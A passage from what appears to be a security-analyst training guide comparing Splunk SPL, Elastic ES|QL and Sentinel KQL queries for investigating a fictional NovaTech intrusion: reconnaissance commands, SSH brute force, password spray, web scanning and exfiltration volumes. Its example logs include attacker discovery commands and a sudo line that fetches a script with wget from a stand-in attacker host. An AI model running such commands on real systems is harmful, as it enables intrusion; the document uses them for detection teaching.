| Remove columns | `fields - a b` | `DROP a, b` | `project-away a, b` | Remove column |
| Rename | `rename a AS b` | `RENAME a AS b` | `project-rename b = a` | Custom label (Lens) |
| Compute a field | `eval x = ...` | `EVAL x = ...` | `extend x = ...` | Runtime field |
| Sort | `sort - x` / `sort + x` | `SORT x DESC` | `sort by x desc` (`order by`) | Click column header |
| First N | `head 10` | `LIMIT 10` | `take 10` (any rows!) / `top 10 by x` | Sample size |
| Last N | `tail 10` | `SORT ... ASC \| LIMIT` | `top 10 by x asc` | — |
| Unique rows | `dedup a` | `STATS ... BY a` | `distinct a` | — |
| Latest row per group | `dedup a` (keeps newest) | `STATS MAX(@timestamp) BY a` | `summarize arg_max(TimeGenerated, *) by a` | — |
| Fill blanks | `fillnull value="-"` | `COALESCE(a, "-")` | `coalesce(a, "-")` | — |

---

## 7.1 Choose and order columns

**Question: show exactly what ran on WS-ANITA between 09:40 and 09:42 on Day 2.**

**Splunk**

```spl
index=windows sourcetype=novatech:winsec EventID=4688 host=WS-ANITA
    earliest="03/11/2026:09:40:00" latest="03/11/2026:09:42:00"
| table _time NewProcessName CommandLine ParentProcessName
| sort _time
```

* `table` keeps only these fields, **in this order**, and outputs a table.
* `fields` also selects fields but keeps the events as events, and it is faster (it runs on the indexers). Use `fields` early to cut data and `table` at the end for display.

**Elastic (ES|QL)**

```esql
FROM novatech-windows
| WHERE event.code == "4688" AND host.name == "WS-ANITA"
    AND @timestamp >= TO_DATETIME("2026-03-11T09:40:00Z") AND @timestamp < TO_DATETIME("2026-03-11T09:42:00Z")
| KEEP @timestamp, process.name, process.command_line, process.parent.name
| SORT @timestamp ASC
```

In **Discover** with Kibana KQL `event.code : "4688" and host.name : "WS-ANITA"`, click **"+" (add field as column)** on `process.name`, `process.command_line` and `process.parent.name`.

**Sentinel (KQL)**

```kql
SecurityEvent
| where TimeGenerated between (datetime(2026-03-11 09:40) .. datetime(2026-03-11 09:42))
| where EventID == 4688 and Computer == "WS-ANITA"
| project TimeGenerated, Process, CommandLine, ParentProcessName
| sort by TimeGenerated asc
```

**Result:**

| Time (UTC) | Process | CommandLine | Parent |
|-----------|---------|-------------|--------|
| 09:40:02 | cmd.exe | `cmd.exe /c` | **svchost-upd.exe** (AppData\Roaming) |
| 09:40:08 | whoami.exe | `whoami /all` | cmd.exe |
| 09:40:17 | net.exe | `net user /domain` | cmd.exe |
| 09:40:26 | net.exe | `net group "Domain Admins" /domain` | cmd.exe |
| 09:40:35 | nltest.exe | `nltest /dclist:novatech.local` | cmd.exe |
| 09:40:44 | ipconfig.exe | `ipconfig /all` | cmd.exe |
| 09:40:53 | systeminfo.exe | `systeminfo` | cmd.exe |
| 09:41:22 | OUTLOOK.EXE | `"OUTLOOK.EXE"` | explorer.exe |

Six discovery commands in 51 seconds, all children of a `cmd.exe` spawned by an executable in AppData. That is **hands-on-keyboard reconnaissance** (MITRE T1033, T1087.002, T1069.002, T1482, T1016, T1082). The Outlook launch is Anita's normal work.

---

## 7.2 Compute new fields (eval / EVAL / extend)

**Question: show the 5 largest firewall sessions, with size in MB.**

**Splunk**

```spl
index=network sourcetype=novatech:fw
| eval MB = round(bytes_out / 1024 / 1024, 1)
| sort - bytes_out
| head 5
| table _time src_ip dst_ip dst_port MB
| rename src_ip AS "Source", dst_ip AS "Destination", MB AS "Sent (MB)"
```

**Elastic (ES|QL)**

```esql
FROM novatech-firewall
| EVAL MB = ROUND(source.bytes / 1024.0 / 1024.0, 1)
| SORT source.bytes DESC
| LIMIT 5
| KEEP @timestamp, source.ip, destination.ip, destination.port, MB
| RENAME source.ip AS Source, destination.ip AS Destination
```

**Sentinel (KQL)**

```kql
CommonSecurityLog
| extend MB = round(SentBytes / 1024.0 / 1024.0, 1)
| top 5 by SentBytes desc
| project TimeGenerated, Source = SourceIP, Destination = DestinationIP, DestinationPort, ['Sent (MB)'] = MB
```

**Result:**

| Time (UTC) | Source | Destination | Port | Sent (MB) |
|-----------|--------|-------------|-----:|----------:|
| 2026-03-11 11:32:54 | 10.10.2.21 | 192.0.2.80 | 443 | 152.2 |
| 2026-03-11 11:25:54 | 10.10.2.21 | 192.0.2.80 | 443 | 152.0 |
| 2026-03-11 11:28:14 | 10.10.2.21 | 192.0.2.80 | 443 | 148.7 |
| 2026-03-11 11:22:24 | 10.10.2.21 | 192.0.2.80 | 443 | 148.6 |
| 2026-03-11 11:27:04 | 10.10.2.21 | 192.0.2.80 | 443 | 147.2 |

**Watch out for integer division.** In ES|QL and KQL, `long / long` = **integer division** (`5 / 2 = 2`). Divide by `1024.0` (a decimal) or convert with `todouble()` / `TO_DOUBLE()`. SPL always uses decimal arithmetic.

**Notes per language**

* SPL `eval` can create several fields at once: `| eval MB=bytes_out/1048576, dir=if(cidrmatch("10.0.0.0/8",dst_ip),"internal","outbound")`.
* KQL `top 5 by X` = `sort by X desc | take 5` in one step. **`take` alone returns arbitrary rows, not the first ones**. Never use `take` to mean "top".
* KQL column names with spaces or special characters need `['Sent (MB)']`. In ES|QL use backticks: `` `Sent MB` ``.
* SPL `rename` with wildcards: `rename winlog.event_data.* AS *`.

---

## 7.3 Conditional fields: if / case

**Question: label each logon type with a readable name.**

```spl
index=windows sourcetype=novatech:winsec EventID=4624
| eval logon_name = case(LogonType==2,"Interactive", LogonType==3,"Network",
                         LogonType==5,"Service", LogonType==10,"RDP", true(),"Other")
| stats count by logon_name
```

```esql
FROM novatech-windows
| WHERE event.code == "4624"
| EVAL lt = TO_INTEGER(winlog.event_data.LogonType)
| EVAL logon_name = CASE(lt == 2, "Interactive", lt == 3, "Network", lt == 5, "Service", lt == 10, "RDP", "Other")
| STATS count = COUNT(*) BY logon_name
```

```kql
SecurityEvent
| where EventID == 4624
| extend LogonName = case(LogonType == 2, "Interactive", LogonType == 3, "Network",
                          LogonType == 5, "Service", LogonType == 10, "RDP", "Other")
| summarize count() by LogonName
```

| logon_name | count |
|-----------|------:|
| Network | 166 |
| Interactive | 10 |
| Service | 2 |
| RDP | 2 |

| | Two-way if | Multi-way | Default branch |
|-|-----------|-----------|----------------|
| SPL | `if(cond, a, b)` | `case(c1,v1, c2,v2, ...)` | `true(), "Other"` (last pair) |
| ES\|QL | `CASE(cond, a, b)` | `CASE(c1, v1, c2, v2, ..., default)` | last single value |
| KQL | `iff(cond, a, b)` (also `iif`) | `case(c1, v1, c2, v2, ..., default)` | last value (required) |

> `winlog.event_data.LogonType` is stored as a **string** in Elastic (all Windows `event_data` values are strings in Winlogbeat style), so we convert it with `TO_INTEGER()`. Type conversion: SPL `tonumber()`/`tostring()`, ES|QL `TO_INTEGER()`/`TO_LONG()`/`TO_DOUBLE()`/`TO_STRING()`/`TO_IP()`/`TO_DATETIME()`, KQL `toint()`/`tolong()`/`todouble()`/`tostring()`/`todatetime()`.

---

## 7.4 De-duplicate and "latest record per group"

**Question: when and where did each account last log on?** (Useful when scoping a compromised account.)

**Splunk** (`dedup` keeps the **first event it sees** per value. Results come newest-first, so that is the latest.)

```spl
index=windows sourcetype=novatech:winsec EventID=4624
| dedup TargetUserName
| table TargetUserName _time host IpAddress
```

**Elastic (ES|QL)**: no `dedup`. Aggregate instead:

```esql
FROM novatech-windows
| WHERE event.code == "4624"
| STATS last_logon = MAX(@timestamp), hosts = VALUES(host.name) BY user.name
| SORT last_logon ASC
```

**Sentinel (KQL)**: `arg_max()` returns the **whole row** with the highest value. This is one of the most-used KQL functions:

```kql
SecurityEvent
| where EventID == 4624
| summarize arg_max(TimeGenerated, Computer, IpAddress) by TargetUserName
| sort by TimeGenerated asc
```

**Result:**

| User | Last logon (UTC) | Host | From |
|------|------------------|------|------|
| anita.sharma | 2026-03-11 10:47:05 | WIN-FS01 | 10.10.2.21 |
| admin.it | 2026-03-11 11:24:33 | WIN-DC01 | 10.10.2.22 |
| karan.mehta | 2026-03-11 12:36:30 | WIN-FS01 | 10.10.2.24 |
| priya.nair | 2026-03-11 12:40:09 | WIN-FS01 | 10.10.2.23 |
| rahul.verma | 2026-03-11 12:43:08 | WIN-DC01 | 10.10.2.22 |
| sneha.iyer | 2026-03-11 12:45:43 | WIN-FS01 | 10.10.2.25 |
| svc_backup | 2026-03-11 20:30:10 | WIN-FS01 | - |

Variations:

* `arg_max(TimeGenerated, *)` keeps every column. `arg_min()` gives the **first** row.
* SPL alternatives: `stats latest(_time) as last latest(host) as host by TargetUserName`, or `dedup TargetUserName sortby -_time`.
* ES|QL has no `arg_max`. `STATS ... BY` gives aggregates, so other columns must be aggregated too (`VALUES()`, `MAX()`). Newer versions add functions such as `TOP()`, but `MAX(@timestamp)` + `VALUES()` works everywhere.

**Unique values only**

```spl
index=windows sourcetype=novatech:winsec EventID=4688 host=WS-ANITA
| eval process = mvindex(split(NewProcessName, "\\"), -1)
| dedup process
| table process
```

```kql
SecurityEvent | where EventID == 4688 and Computer == "WS-ANITA" | distinct Process
```

```esql
FROM novatech-windows | WHERE event.code == "4688" AND host.name == "WS-ANITA"
| STATS BY process.name
```

**Result:** 17 distinct processes. EXCEL, OUTLOOK, chrome, ms-teams and notepad are normal. WINWORD, powershell, **svchost-upd.exe**, cmd, whoami, net, nltest, ipconfig, systeminfo, **rundll32**, **PsExec** and schtasks are all from the attack, and all ran only on Day 2.

---

## 7.5 Fill blanks, coalesce, and remove noise columns

**Question: one "user" column for all Windows events.** (Logon events use `TargetUserName`, other events use `SubjectUserName`.)

```spl
index=windows sourcetype=novatech:winsec
| eval actor = coalesce(TargetUserName, SubjectUserName)
| fillnull value="-" IpAddress
| fields - _raw Keywords Provider Channel
| table _time host EventID actor IpAddress
```

```esql
FROM novatech-windows
| EVAL actor = COALESCE(winlog.event_data.TargetUserName, winlog.event_data.SubjectUserName)
| EVAL ip = COALESCE(TO_STRING(source.ip), "-")
| KEEP @timestamp, host.name, event.code, actor, ip
```

```kql
SecurityEvent
| extend Actor = coalesce(TargetUserName, SubjectUserName),
         IpAddress = iff(isempty(IpAddress), "-", IpAddress)
| project-away Channel, EventSourceName
| project TimeGenerated, Computer, EventID, Actor, IpAddress
```

`coalesce()` returns the first non-empty argument. It is the same function name in all three languages.

---

## 7.6 Practice

1. The 10 most recent Sysmon network connections (EventID 3) from WS-ANITA with image, destination IP and port.
2. Add a field `direction` = `"inbound"` when the destination IP is `203.0.113.x`, otherwise `"outbound"`, then list 5 inbound sessions. (SPL `if(cidrmatch("203.0.113.0/24",dst_ip),...)`, KQL `iff(ipv4_is_in_range(...),...)`, ES|QL `CASE(CIDR_MATCH(...),...)`)
3. The first ever process creation for each workstation (use `arg_min` / `stats earliest()` / `MIN(@timestamp)`).
4. A clean table of nginx requests from `198.51.100.23` with only time, status and URI, newest first.

### Remember it

```
SPL:    ... | eval new=expr | table a b new | rename a AS A | sort - new | head 5 | dedup a
ES|QL:  ... | EVAL new = expr | KEEP a, b, new | RENAME a AS A | SORT new DESC | LIMIT 5
KQL:    ... | extend new = expr | project a, b, new | project-rename A = a | top 5 by new
KQL:    latest row per key →  summarize arg_max(TimeGenerated, *) by key
```


<div style="page-break-before: always"></div>

# Chapter 8 — Aggregation and Statistics

Counting is the heart of detection. Brute force is a **count**. Password spray is a **distinct count**. Exfiltration is a **sum**. Beaconing is a **standard deviation**. If you master this chapter you can write most detections.

| | SPL | ES\|QL | KQL (Kusto) |
|-|-----|-------|-------------|
| Command | `stats` | `STATS ... BY` | `summarize ... by` |
| Count rows | `count` | `COUNT(*)` | `count()` |
| Count non-null field | `count(f)` | `COUNT(f)` | `countif(isnotempty(f))` |
| Distinct count | `dc(f)` / `distinct_count(f)` | `COUNT_DISTINCT(f)` | `dcount(f)` (approximate, fast) / `count_distinct(f)` (exact) |
| Sum / avg / min / max | `sum avg min max` | `SUM AVG MIN MAX` | `sum avg min max` |
| Median / percentile | `median(f)`, `perc95(f)` | `MEDIAN(f)`, `PERCENTILE(f, 95)` | `percentile(f, 95)`, `percentiles(f, 50, 95)` |
| Std deviation | `stdev(f)` | `STD_DEV(f)` (newer versions) | `stdev(f)` |
| List of values | `values(f)` (unique, sorted), `list(f)` (all) | `VALUES(f)` | `make_set(f)` (unique), `make_list(f)` (all) |
| First / last seen | `earliest(f)`, `latest(f)`, `min(_time)` | `MIN(@timestamp)`, `MAX(@timestamp)` | `min(TimeGenerated)`, `arg_min()/arg_max()` |
| Conditional count | `count(eval(x>5))` | `COUNT(*) WHERE x > 5` (9.x) / `SUM(CASE(x>5,1,0))` | `countif(x > 5)`, `sumif()`, `dcountif()` |
| Time buckets | `timechart span=1h` / `bin _time span=1h` | `BUCKET(@timestamp, 1 hour)` | `bin(TimeGenerated, 1h)` |
| Top values | `top f` / `rare f` | `STATS c=COUNT(*) BY f \| SORT c DESC \| LIMIT 10` | `top 10 by count_` / `top-nested` |
| Add aggregate to every row | `eventstats` | `INLINE STATS` (newer, preview) | `join` back, or `as`/`toscalar()` |

---

## 8.1 Count by a field

**Question: where are the failed Windows logons coming from?**

```spl
index=windows sourcetype=novatech:winsec EventID=4625
| stats count AS failures, dc(TargetUserName) AS users BY IpAddress
| sort - failures
```

```esql
FROM novatech-windows
| WHERE event.code == "4625"
| STATS failures = COUNT(*), users = COUNT_DISTINCT(user.name) BY source.ip
| SORT failures DESC
```

```kql
SecurityEvent
| where EventID == 4625
| summarize Failures = count(), Users = dcount(TargetUserName) by IpAddress
| sort by Failures desc
```

| Source IP | Failures | Distinct users |
|-----------|---------:|---------------:|
| 198.51.100.150 | 60 | 6 |
| 127.0.0.1 | 4 | 4 |

`127.0.0.1` = local console typos (one per user, normal). `198.51.100.150` = an **internet IP** trying 6 different names: brute force or spray against the exposed RDP server.

**Kibana (no code):** in Discover filter `event.code : "4625"`, then click `source.ip` in the field list for its **top 5 values**. Or use **Lens**: drag `source.ip` onto the canvas → *Top values* + *Count*.

---

## 8.2 Many statistics at once

**Question: summarise every source of failed SSH logins: attempts, users tried, first and last time.**

```spl
index=linux sourcetype=linux_secure ssh_result=Failed
| stats count AS attempts dc(user) AS users values(user) AS user_list
        min(_time) AS first max(_time) AS last BY src
| eval duration_min = round((last - first) / 60, 1)
| convert ctime(first) ctime(last)
| sort - attempts
```

```esql
FROM novatech-linux
| WHERE system.auth.ssh.event == "Failed"
| STATS attempts = COUNT(*), users = COUNT_DISTINCT(user.name), user_list = VALUES(user.name),
        first = MIN(@timestamp), last = MAX(@timestamp) BY source.ip
| EVAL duration_min = DATE_DIFF("minute", first, last)
| SORT attempts DESC
```

```kql
SshAuth
| where SshResult == "Failed"
| summarize Attempts = count(), Users = dcount(User), UserList = make_set(User),
            First = min(TimeGenerated), Last = max(TimeGenerated) by SrcIP
| extend DurationMin = datetime_diff("minute", Last, First)
| sort by Attempts desc
```

| Source IP | Attempts | Users | First (UTC) | Last (UTC) | Note |
|-----------|---------:|------:|-------------|------------|------|
| **198.51.100.77** | **120** | 6 | 03-11 02:10:07 | 03-11 02:24:26 | **14 min burst**, then success |
| 198.51.100.11 | 12 | 6 | 03-10 15:37 | 03-11 10:40 | Background scanner (low and slow) |
| 198.51.100.180 | 12 | 6 | 03-10 18:58 | 03-11 11:47 | Background scanner |
| 198.51.100.45 | 12 | 5 | 03-10 20:21 | 03-11 20:53 | Background scanner |
| 198.51.100.99 | 9 | 4 | 03-10 16:56 | 03-11 15:32 | Background scanner |

`users` for 198.51.100.77 = `admin, deploy, oracle, root, test, ubuntu`.

**Lesson:** the "attempts" number alone separates the real attack from internet noise. That is why brute-force rules use a **threshold in a short window** (for example, more than 20 in 10 minutes).

> **`dcount()` in KQL is approximate** (HyperLogLog, with a tiny error at large scale). It is exact for small numbers like these. Use `count_distinct()` when you need exact results on big data. Splunk `dc()` is exact. ES|QL `COUNT_DISTINCT` is approximate above a precision threshold (default 3,000).

---

## 8.3 Distinct count: spotting a password spray

Brute force = **many passwords, one user**. Password spray = **one or two passwords, many users** (it avoids account lockout). So spray detection uses `dc(user)`.

**Question: which IPs failed to sign in to Entra ID for many different accounts?**

```spl
index=cloud sourcetype=novatech:signin ResultType!=0
| stats count dc(UserPrincipalName) AS users values(ResultType) AS codes
        values(UserAgent) AS ua BY IPAddress
| where users >= 5
```

```esql
FROM novatech-signin
| WHERE event.outcome == "failure"
| STATS attempts = COUNT(*), users = COUNT_DISTINCT(user.name), codes = VALUES(azure.signinlogs.result_type) BY source.ip
| WHERE users >= 5
```

```kql
SigninLogs
| where ResultType != "0"
| summarize Attempts = count(), Users = dcount(UserPrincipalName),
            Codes = make_set(ResultType), UA = make_set(UserAgent) by IPAddress
| where Users >= 5
```

| IP | Attempts | Users | Codes | User agent |
|----|---------:|------:|-------|-----------|
| 198.51.100.200 | 22 | 22 | 50034, 50126 | python-requests/2.31.0 |

(The office IP `203.0.113.5` had 6 failures across 4 users, which is normal typos, so the `>= 5` filter drops it.)

17 of the 22 accounts don't exist (`50034`). The attacker was guessing names (`ceo`, `payroll`, `hr` ...). The 5 real users got `50126` (wrong password). No success, but you would still **reset passwords for the 5 real users** and block the IP, because spraying usually continues later with new passwords.

---

## 8.4 Top and rare values

**Question: which user agents hit the website?**

```spl
index=web sourcetype=access_combined
| top limit=6 useragent
```

`top` returns `count` and `percent` columns. `rare` gives the least common values. Both have `by` and `limit` options.

```esql
FROM novatech-web
| STATS hits = COUNT(*) BY user_agent.original
| SORT hits DESC
| LIMIT 6
```

```kql
NginxAccess
| summarize Hits = count() by UserAgent
| top 6 by Hits
```

Top 6: four normal browser UAs (767–852 hits each), then `sqlmap/1.8.2#stable (https://sqlmap.org)` (110) and Googlebot (50).

**The rare side** (`| rare useragent`) shows 90 **unique** Nikto user agents. Nikto puts a test number in each UA (`... (Nikto/2.5.0) (Evasions:None) (Test:000087)`). Rare-value hunting works, but only after you **normalise** the value. Extract the tool name first (`rex`/`extract`, Chapter 9):

```spl
index=web | rex field=useragent "(?<tool>Nikto|sqlmap|Googlebot|Chrome|Firefox|Safari)" | stats count by tool
```

```kql
NginxAccess
| extend Tool = extract(@"(Nikto|sqlmap|Googlebot|Chrome|Firefox|Safari)", 1, UserAgent)
| summarize count() by Tool
```

| tool | count |
|------|------:|
| Chrome | 1671 |
| Safari | 782 |
| Firefox | 767 |
| sqlmap | 110 |
| Nikto | 90 |
| Googlebot | 50 |

KQL also has `top-nested` for "top N inside top N" (for example, top 3 IPs and their top 2 URLs each):

```kql
NginxAccess
| top-nested 3 of ClientIP by count(), top-nested 2 of UriPath by count()
```

---

## 8.5 Two-dimensional tables: chart / pivot

**Question: for the attacking IP, which tool produced which HTTP status?**

```spl
index=web sourcetype=access_combined clientip=198.51.100.23
| rex field=useragent "(?<tool>Nikto|sqlmap|Chrome)"
| chart count OVER tool BY status
```

```kql
NginxAccess
| where ClientIP == "198.51.100.23"
| extend Tool = extract(@"(Nikto|sqlmap|Chrome)", 1, UserAgent)
| evaluate pivot(Status, count(), Tool)
```

```esql
FROM novatech-web
| WHERE source.ip == TO_IP("198.51.100.23")
| GROK user_agent.original "%{DATA}(?<tool>Nikto|sqlmap|Chrome)%{GREEDYDATA}"
| STATS hits = COUNT(*) BY tool, http.response.status_code
| SORT tool, http.response.status_code
```

(ES|QL returns long format. Lens can show it as a table with columns per status.)

| tool | 200 | 400 | 403 | 404 | 500 |
|------|----:|----:|----:|----:|----:|
| Chrome (manual traversal) | **1** | 9 | 0 | 10 | 0 |
| Nikto | 0 | 0 | 3 | 87 | 0 |
| sqlmap | 91 | 0 | 0 | 0 | 19 |

The 404 wall is scanning (normal noise for a public site). **The 500s from sqlmap mean the SQL injection broke a database query**, so the app is probably vulnerable. **The single 200 on a traversal request is a successful file read** (Chapter 9 finds it). Status codes give you the outcome of web attacks.

* SPL: `chart count OVER x BY y` (x = rows, y = columns). `xyseries` / `untable` convert between wide and long formats.
* KQL: `evaluate pivot(ColumnToPivot, aggregation, GroupByColumns)`.

---

## 8.6 Time-series counts: timechart / bin / BUCKET

**Question: failed SSH logins per hour. When was the spike?**

```spl
index=linux sourcetype=linux_secure ssh_result=Failed
| timechart span=1h count
```

`timechart` always uses `_time` as the x-axis and fills empty buckets with 0. `timechart span=1h count BY src limit=5` gives one series per source (top 5 plus "OTHER").

```esql
FROM novatech-linux
| WHERE system.auth.ssh.event == "Failed"
| STATS failures = COUNT(*) BY hour = BUCKET(@timestamp, 1 hour)
| SORT hour
```

```kql
SshAuth
| where SshResult == "Failed"
| summarize Failures = count() by bin(TimeGenerated, 1h)
| render timechart
```

Non-empty hours:

| Hour (UTC) | Failures |
|-----------|---------:|
| 03-10 15:00 | 8 |
| 03-10 16:00 | 4 |
| 03-10 18:00 | 6 |
| 03-10 20:00 | 5 |
| **03-11 02:00** | **120** |
| 03-11 10:00 | 4 |
| 03-11 11:00 | 6 |
| 03-11 15:00 | 5 |
| 03-11 20:00 | 7 |

> `bin()`/`BUCKET()` **do not create empty buckets**. Only `timechart` does. In KQL use `make-series Failures=count() default=0 on TimeGenerated from datetime(2026-03-10) to datetime(2026-03-12) step 1h` when you need zeros, for example for anomaly functions such as `series_decompose_anomalies()`.

**Kibana:** Lens → *Bar vertical* → X-axis `@timestamp` (date histogram, 1 h) → Y-axis *Count* → filter `system.auth.ssh.event : "Failed"`.

---

## 8.7 Conditional aggregation: compare two days

**Question: how much did each workstation upload on Day 1 vs Day 2?**

```spl
index=network sourcetype=novatech:fw src_ip=10.10.2.*
| eval day = strftime(_time, "%Y-%m-%d")
| stats sum(eval(if(day="2026-03-10", bytes_out, 0))) AS day1
        sum(eval(if(day="2026-03-11", bytes_out, 0))) AS day2 BY src_ip
| eval day1_MB = round(day1/1048576, 1), day2_MB = round(day2/1048576, 1), ratio = round(day2/day1, 1)
| table src_ip day1_MB day2_MB ratio
```

```esql
FROM novatech-firewall
| WHERE CIDR_MATCH(source.ip, "10.10.2.0/24")
| EVAL d1 = CASE(@timestamp < TO_DATETIME("2026-03-11T00:00:00Z"), source.bytes, 0),
       d2 = CASE(@timestamp >= TO_DATETIME("2026-03-11T00:00:00Z"), source.bytes, 0)
| STATS day1 = SUM(d1), day2 = SUM(d2) BY source.ip
| EVAL day1_MB = ROUND(day1 / 1048576.0, 1), day2_MB = ROUND(day2 / 1048576.0, 1), ratio = ROUND(day2 * 1.0 / day1, 1)
| KEEP source.ip, day1_MB, day2_MB, ratio
```

```kql
CommonSecurityLog
| where ipv4_is_in_range(SourceIP, "10.10.2.0/24")
| summarize Day1 = sumif(SentBytes, TimeGenerated <  datetime(2026-03-11)),
            Day2 = sumif(SentBytes, TimeGenerated >= datetime(2026-03-11)) by SourceIP
| extend Day1_MB = round(Day1 / 1048576.0, 1), Day2_MB = round(Day2 / 1048576.0, 1),
         Ratio = round(todouble(Day2) / Day1, 1)
| project SourceIP, Day1_MB, Day2_MB, Ratio
```

| Workstation | Day 1 MB | Day 2 MB | Ratio |
|-------------|---------:|---------:|------:|
| **10.10.2.21 (WS-ANITA)** | 1.8 | **1758.7** | **997.1** |
| 10.10.2.22 | 1.6 | 1.7 | 1.0 |
| 10.10.2.23 | 2.2 | 2.1 | 1.0 |
| 10.10.2.24 | 1.8 | 1.8 | 1.0 |
| 10.10.2.25 | 1.6 | 1.6 | 1.0 |

A ~1000× jump against the host's **own baseline** is about as clear as anomaly detection gets.

---

## 8.8 Distribution statistics: avg, median, percentile, max

**Question: what does a "normal" outbound session look like per workstation?**

```spl
index=network sourcetype=novatech:fw src_ip=10.10.2.*
| stats count AS sessions avg(bytes_out) AS avg median(bytes_out) AS p50
        perc95(bytes_out) AS p95 max(bytes_out) AS max BY src_ip
```

```esql
FROM novatech-firewall
| WHERE CIDR_MATCH(source.ip, "10.10.2.0/24")
| STATS sessions = COUNT(*), avg = AVG(source.bytes), p50 = MEDIAN(source.bytes),
        p95 = PERCENTILE(source.bytes, 95), max = MAX(source.bytes) BY source.ip
```

```kql
CommonSecurityLog
| where ipv4_is_in_range(SourceIP, "10.10.2.0/24")
| summarize Sessions = count(), Avg = avg(SentBytes), percentiles(SentBytes, 50, 95), Max = max(SentBytes) by SourceIP
```

| Source | Sessions | Avg (bytes) | Median | p95 | Max |
|--------|---------:|------------:|-------:|----:|----:|
| 10.10.2.21 | 312 | 5,916,719 | **598** | 56,560 | **159,555,200** |
| 10.10.2.22 | 130 | 26,922 | 22,226 | 58,271 | 59,812 |
| 10.10.2.23 | 133 | 33,878 | 37,433 | 58,060 | 59,848 |
| 10.10.2.24 | 124 | 30,658 | 32,998 | 57,614 | 59,956 |
| 10.10.2.25 | 120 | 28,007 | 27,420 | 55,505 | 58,997 |

(Percentile methods differ slightly between engines, so the last digits may vary.)

* The **average** of 10.10.2.21 is pulled up by 12 huge outliers. That is why baselines use the **median/percentiles**, which outliers don't move much.
* Its **median** is tiny (598 bytes) because 165 beacon connections are small (380–620 bytes). Many tiny, regular connections is the C2 pattern (Chapter 10).
* A simple rule "session bytes > 10 × the host's p95" would catch every exfil session and nothing else.

---

## 8.9 Adding aggregates back to each row: eventstats

Sometimes you need **each event plus a group total**, for example "what % of all web traffic came from this IP?"

```spl
index=web sourcetype=access_combined
| stats count BY clientip
| eventstats sum(count) AS total
| eval pct = round(100 * count / total, 2)
| sort - count | head 5
```

```kql
let Total = toscalar(NginxAccess | count);
NginxAccess
| summarize Hits = count() by ClientIP
| extend Pct = round(100.0 * Hits / Total, 2)
| top 5 by Hits
```

```esql
FROM novatech-web
| STATS hits = COUNT(*) BY source.ip
| SORT hits DESC
| LIMIT 5
// ES|QL has no eventstats in most versions. Get the total with a second query
// (FROM novatech-web | STATS COUNT(*)), or use INLINE STATS where your version supports it.
```

| clientip | count | pct |
|----------|------:|----:|
| 198.51.100.23 | 220 | 6.34 |
| 103.21.82.194 | 21 | 0.61 |
| 106.51.111.254 | 21 | 0.61 |
| 117.96.52.130 | 20 | 0.58 |
| 122.161.229.4 | 19 | 0.55 |

One IP out of 347 produced 6% of all traffic in 12 minutes. **SPL `eventstats`** adds the aggregate to every row without collapsing them. **`streamstats`** does the same cumulatively in event order (Chapter 10). In KQL, `toscalar()` turns a one-value query into a constant you can reuse.

---

## 8.10 Practice

1. Count Sysmon events per EventID per host (`stats count by host EventID` / `summarize count() by Computer, EventID`).
2. Top 5 destination ports in denied firewall traffic. *(The scanner gives 400 unique ports.)*
3. For each DNS client, count queries and distinct domains. Which client stands out? *(10.10.2.21: 479 queries.)*
4. Per Linux host, how many distinct users ran sudo? *(web-prod-01: rahul.verma and deploy.)*
5. Hourly count of nginx 404s. Which hour spikes?

### Remember it

```
SPL    | stats count dc(user) AS users values(user) sum(bytes) avg(x) perc95(x) BY src
ES|QL  | STATS c = COUNT(*), users = COUNT_DISTINCT(user.name), list = VALUES(user.name),
         total = SUM(bytes), p95 = PERCENTILE(x, 95) BY source.ip
KQL    | summarize Count=count(), Users=dcount(User), List=make_set(User), Total=sum(Bytes),
         percentiles(X, 95) by SrcIP
Time   SPL timechart span=1h | ES|QL BY BUCKET(@timestamp, 1 hour) | KQL by bin(TimeGenerated, 1h)
If     SPL count(eval(cond)) | ES|QL SUM(CASE(cond,1,0)) | KQL countif(cond) / sumif(x, cond)
```


<div style="page-break-before: always"></div>

# Chapter 9 — Strings, Regex and Parsing at Search Time

Real logs are messy. You will often have a field that holds a whole sentence, a URL-encoded attack, a base64 blob, or nested JSON. This chapter teaches you to **pull out what you need while you search**.

| Task | SPL | ES\|QL | KQL (Kusto) |
|------|-----|-------|-------------|
| Regex → new fields | `rex field=f "(?<name>...)"` | `GROK f "%{PATTERN:name}"` | `extract(@"re", 1, f)`, `parse kind=regex` |
| Delimiter/template parsing | `rex` (or `extract`) | `DISSECT f "%{a} - %{b}"` | `parse f with a " - " b` |
| All regex matches | `rex max_match=0` | (GROK returns first) | `extract_all(@"re", f)` |
| Regex filter | `regex f="re"` / `where match(f,"re")` | `WHERE f RLIKE "re"` | `where f matches regex "re"` |
| Wildcard filter | `where like(f, "%x%")` | `WHERE f LIKE "*x*"` | `where f contains "x"` / `has` |
| Lower / upper | `lower() upper()` | `TO_LOWER() TO_UPPER()` | `tolower() toupper()` |
| Length | `len()` | `LENGTH()` | `strlen()` |
| Substring | `substr(f, start, len)` (1-based) | `SUBSTRING(f, start, len)` (1-based) | `substring(f, start, len)` (**0-based**) |
| Replace | `replace(f, "re", "new")` | `REPLACE(f, "re", "new")` | `replace_string(f, "old", "new")`, `replace_regex(f, @"re", "new")` |
| Split | `split(f, ",")` → multivalue | `SPLIT(f, ",")` → multivalue | `split(f, ",")` → dynamic array |
| Join strings | `a.b` or `a." ".b` / `mvjoin()` | `CONCAT(a, " ", b)` / `MV_CONCAT()` | `strcat(a, " ", b)` / `strcat_array()` |
| Trim | `trim()` | `TRIM()` | `trim(@"\s", f)` |
| URL decode | `urldecode()` | — (match encoded text) | `url_decode()` |
| Base64 decode | app (e.g. DECRYPT2) | `FROM_BASE64()` | `base64_decode_tostring()` |
| JSON | `spath` / `KV_MODE=json` | already fields (ingest) | `parse_json()`, `f.key`, `bag_unpack` |
| Multivalue expand | `mvexpand` | `MV_EXPAND` | `mv-expand` |

> **Regex engines differ.** SPL and KQL use PCRE/RE2-style regex (`\d`, `\s`, `\b`, `(?i)`). ES|QL `RLIKE` and Lucene use **Lucene regular expressions**, which support no `\d`/`\s`/`\b` shortcuts, no `(?i)` flag, and must match the **whole** string. In ES|QL, prefer `LIKE` with wildcards and `TO_LOWER()`, or `GROK`, which uses normal regex inside patterns.

---

## 9.1 Extract fields with a regex: what did the attacker run with sudo?

The raw line: `deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/wget http://192.0.2.50/x.sh -O /tmp/x.sh`

**Splunk: `rex`**

```spl
index=linux sourcetype=linux_secure "COMMAND="
